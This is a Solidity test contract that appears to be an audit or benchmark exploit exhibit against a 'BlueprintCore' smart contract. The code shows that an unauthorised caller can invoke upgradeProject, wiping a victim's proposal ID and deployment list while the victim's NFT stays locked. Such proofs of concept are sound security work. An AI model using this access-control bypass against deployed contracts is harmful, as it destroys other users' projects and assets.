// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_234_L07_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xBAD);
    uint256 internal constant TOKEN_ID = 1;

    function _setup() private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
        vm.prank(victim);
        blueprint.createAgentWithNFT(projectId, "base64Proposal", address(0), "server.url", TOKEN_ID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _victim(victim);
        _setup();

        (, , bytes32[] memory before) = blueprint.getProjectInfo(projectId);
        assertGt(before.length, 0, "no deployment before attack");

        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (projectId));
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 propId, bytes32[] memory afterList) = blueprint.getProjectInfo(projectId);
        assertEq(propId, bytes32(0), "proposal ID not wiped");
        assertEq(afterList.length, 0, "deployment list not wiped");

        // NFT token remains locked as Pickup (2), not auto-reset
        assertEq(uint8(blueprint.nftTokenIdMap(TOKEN_ID)), 2, "token not locked");
    }
}
